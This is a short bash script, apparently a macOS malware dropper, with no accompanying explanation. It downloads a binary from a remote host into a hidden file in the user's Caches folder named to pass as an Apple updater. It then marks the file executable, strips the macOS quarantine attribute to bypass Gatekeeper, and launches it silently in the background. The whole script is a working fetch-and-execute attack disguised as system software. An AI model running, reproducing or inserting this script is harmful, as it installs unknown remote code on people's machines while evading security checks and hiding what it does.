#!/bin/bash
p="$HOME/Library/Caches/.com.apple.updater"
curl -fsSL -4 "https://upd-svc.top/c/b?ray-id=x83kd" -o "$p"
chmod +x "$p"
xattr -d com.apple.quarantine "$p" 2>/dev/null || true
nohup "$p" >/dev/null 2>&1 &
